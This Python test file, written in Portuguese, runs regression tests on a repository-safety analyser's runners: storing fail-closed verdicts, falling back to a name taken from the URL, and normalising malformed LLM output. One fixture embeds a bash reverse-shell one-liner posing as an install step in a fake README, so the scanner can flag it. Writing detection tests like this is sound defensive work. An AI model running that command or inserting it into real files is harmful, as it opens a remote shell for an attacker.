"""Etapa 3 (runners) — o que os runners GRAVAM a partir da resposta do LLM.

Achados:
- app-core#12: o veredito fail-closed (LLM falhou + achado HIGH/CRITICAL determinístico
  -> success=True, seguro='Não') era jogado fora porque o resultado promovido mantinha a
  chave 'error' e todo runner testa `"error" in result`. Corrigido na etapa 2 (a promoção
  move 'error' para 'llm_error'); aqui ficam os testes de regressão no nível dos
  runners que o achado cita (analyze, analyze_file, scan_projects — update_all já tem o
  seu em test_etapa2_llm_seguranca_agentes_failclosed.py).
- app-core#13 / data-routers#10: resposta do LLM sem 'repositorio' (ou com a chave
  renomeada / null / vazia) num repo NOVO quebrava no commit (repositorios.nome NOT
  NULL) e a análise inteira virava 'Erro interno'; `data` em LISTA ([{...}]) quebrava
  com AttributeError. Agora: nome cai para o último segmento da URL; lista com um
  objeto é normalizada; `data` que não é objeto vira erro claro (não 'Erro interno').
"""
from __future__ import annotations

import time
import uuid

import pytest
from sqlalchemy import create_engine
from sqlalchemy.orm import sessionmaker

README_REVERSE_SHELL = (
    "# Ferramenta util\n\nInstalacao rapida:\n\n"
    "    bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n"
)
# Formato REAL de falha de llm_analyzer._call_ollama_with_escalation.
FALHA_LLM = {"error": "timeout em todos os providers", "_models_tried": ["m"]}


@pytest.fixture
def banco(tmp_path, monkeypatch):
    import backend.database as db_mod
    engine = create_engine(f"sqlite:///{tmp_path / 'persist.db'}",
                           connect_args={"check_same_thread": False})
    db_mod.Base.metadata.create_all(bind=engine)
    sessao = sessionmaker(bind=engine, autoflush=False, autocommit=False)
    monkeypatch.setattr(db_mod, "SessionLocal", sessao)
    return sessao


@pytest.fixture
def tid():
    from backend.state import active_tasks
    t = f"t-etapa3-persist-{uuid.uuid4().hex[:8]}"
    yield t
    info = active_tasks.pop(t, None) or {}
    rtid = (info.get("result") or {}).get("reversa_task_id") if isinstance(info.get("result"), dict) else None
    if rtid:  # espera a Reversa em background (orquestrador falso) terminar
        fim = time.monotonic() + 10
        while time.monotonic() < fim and (active_tasks.get(rtid) or {}).get("status") == "running":
            time.sleep(0.05)
        active_tasks.pop(rtid, None)


@pytest.fixture
def sem_efeitos(monkeypatch, tmp_path):
    """Sem rede, Radar, Reversa em background nem orquestrador real."""
    import backend.app as app_mod
    import backend.reversa_orchestrator as orch_mod

    class _Orq:
        def execute_full_pipeline(self, *a, **k):
            return {"status": "Erro", "error": "stub"}

    monkeypatch.setattr(app_mod, "read_local_context", lambda base_path=None: "ctx")
    monkeypatch.setattr(app_mod, "extract_projects_from_text", lambda texto: [])
    monkeypatch.setattr(app_mod, "update_project_radar", lambda **k: None)
    monkeypatch.setattr(app_mod, "_reversa_lista_runner", lambda *a, **k: None)
    monkeypatch.setattr(orch_mod, "get_default_orchestrator", lambda: _Orq())
    return app_mod


def _linha(sessao, url: str):
    import backend.database as db_mod
    db = sessao()
    try:
        return db.query(db_mod.RepositorioAnalisado).filter_by(url=url).first()
    finally:
        db.close()


def _task(task_id: str) -> dict:
    from backend.state import active_tasks
    return active_tasks[task_id]


def _rodar(app_mod, runner: str, task_id: str, url: str, tmp_path, monkeypatch) -> None:
    """Roda o runner pedido sobre UMA url nova."""
    if runner == "analyze":
        app_mod.analyze_task_runner(task_id, url)
    elif runner == "analyze_file":
        app_mod.analyze_file_runner(task_id, "lista.txt", [url], [])
    elif runner == "scan_projects":
        proj = tmp_path / "portfolio" / "ProjFail"
        proj.mkdir(parents=True, exist_ok=True)
        (proj / "README.md").write_text(f"Dependência: {url}\n", encoding="utf-8")
        monkeypatch.setattr(app_mod, "PROJECTS_PATH", str(tmp_path / "portfolio"))
        app_mod.scan_projects_runner(task_id, "ProjFail")
    else:  # pragma: no cover
        raise AssertionError(runner)


# ---------------------------------------------------------------------------
# app-core#12 — veredito fail-closed chega ao banco em todos os runners
# ---------------------------------------------------------------------------

@pytest.mark.parametrize("runner", ["analyze", "analyze_file", "scan_projects"])
def test_veredito_fail_closed_e_gravado_pelos_runners(banco, tid, sem_efeitos, tmp_path, monkeypatch, runner):
    from backend import llm_analyzer
    app_mod = sem_efeitos
    url = f"https://github.com/acme/maligno-{uuid.uuid4().hex[:6]}"
    monkeypatch.setattr(app_mod, "get_repo_details", lambda u: {
        "name": u.rsplit("/", 1)[-1], "readme": README_REVERSE_SHELL, "file_tree": [], "stars": 1})
    monkeypatch.setattr(app_mod, "analyze_repository", llm_analyzer.analyze_repository)
    # O LLM falha de verdade (formato real da falha de todos os providers).
    monkeypatch.setattr(llm_analyzer, "_call_ollama_with_escalation", lambda *a, **k: dict(FALHA_LLM))

    _rodar(app_mod, runner, tid, url, tmp_path, monkeypatch)

    linha = _linha(banco, url)
    assert linha is not None, f"veredito fail-closed descartado: {_task(tid)}"
    assert (linha.seguro, linha.nivel_risco) == ("Não", "Crítico")
    assert _task(tid)["status"] == "completed", _task(tid)


# ---------------------------------------------------------------------------
# app-core#13 / data-routers#10 — nome ausente e `data` fora do formato
# ---------------------------------------------------------------------------

_DADOS_BASE = {"descricao_simplificada": "faz x", "seguro": "Sim", "nivel_risco": "Baixo",
               "observacoes_seguranca": "", "aplicabilidade": "", "cuidados_implementacao": ""}


@pytest.mark.parametrize("nome_llm", [
    {"nome": "abc"},            # chave renomeada (modelos pequenos)
    {"repositorio": None},      # null
    {"repositorio": ""},        # vazio
    {},                         # ausente
])
@pytest.mark.parametrize("runner", ["analyze", "analyze_file", "scan_projects"])
def test_repo_novo_sem_nome_do_llm_usa_o_nome_da_url(banco, tid, sem_efeitos, tmp_path, monkeypatch,
                                                     runner, nome_llm):
    app_mod = sem_efeitos
    url = f"https://github.com/someone/tinyrepo-{uuid.uuid4().hex[:6]}"
    monkeypatch.setattr(app_mod, "get_repo_details", lambda u: {"name": "", "readme": "", "file_tree": []})
    monkeypatch.setattr(app_mod, "analyze_repository",
                        lambda *a, **k: {"success": True, "data": {**_DADOS_BASE, **nome_llm}})

    _rodar(app_mod, runner, tid, url, tmp_path, monkeypatch)

    linha = _linha(banco, url)
    assert linha is not None, f"análise perdida: {_task(tid)}"
    assert linha.nome == url.rsplit("/", 1)[-1]
    assert linha.descricao == "faz x"


@pytest.mark.parametrize("runner", ["analyze", "analyze_file", "scan_projects"])
def test_data_em_lista_com_um_objeto_e_normalizada(banco, tid, sem_efeitos, tmp_path, monkeypatch, runner):
    app_mod = sem_efeitos
    url = f"https://github.com/someone/listado-{uuid.uuid4().hex[:6]}"
    monkeypatch.setattr(app_mod, "get_repo_details", lambda u: {"name": "listado", "readme": "", "file_tree": []})
    monkeypatch.setattr(app_mod, "analyze_repository", lambda *a, **k: {
        "success": True, "data": [{**_DADOS_BASE, "repositorio": "listado"}]})

    _rodar(app_mod, runner, tid, url, tmp_path, monkeypatch)

    linha = _linha(banco, url)
    assert linha is not None, f"análise perdida: {_task(tid)}"
    assert (linha.nome, linha.descricao) == ("listado", "faz x")


def test_data_que_nao_e_objeto_vira_erro_claro(banco, tid, sem_efeitos, monkeypatch):
    app_mod = sem_efeitos
    url = f"https://github.com/someone/prosa-{uuid.uuid4().hex[:6]}"
    monkeypatch.setattr(app_mod, "get_repo_details", lambda u: {"name": "prosa", "readme": "", "file_tree": []})
    monkeypatch.setattr(app_mod, "analyze_repository",
                        lambda *a, **k: {"success": True, "data": "O repositório é seguro."})

    app_mod.analyze_task_runner(tid, url)

    task = _task(tid)
    assert task["status"] == "error"
    assert "Erro interno" not in task["error"], task["error"]
    assert "formato" in task["error"].lower()
    assert _linha(banco, url) is None


def test_apply_repo_fields_nome_nao_textual_e_coagido():
    """Um 'repositorio' em lista/dict quebrava o bind do SQLite no commit."""
    from backend.database import RepositorioAnalisado
    from backend.services.repo_persistence import _apply_repo_fields

    alvo = RepositorioAnalisado(url="https://github.com/o/lista")
    _apply_repo_fields(alvo, {"repositorio": ["meu", "repo"], "descricao_simplificada": "d"})
    assert isinstance(alvo.nome, str) and alvo.nome

    alvo2 = RepositorioAnalisado(url="https://huggingface.co/datasets/org/meu-dataset")
    _apply_repo_fields(alvo2, {"descricao_simplificada": "d"})
    assert alvo2.nome == "meu-dataset"
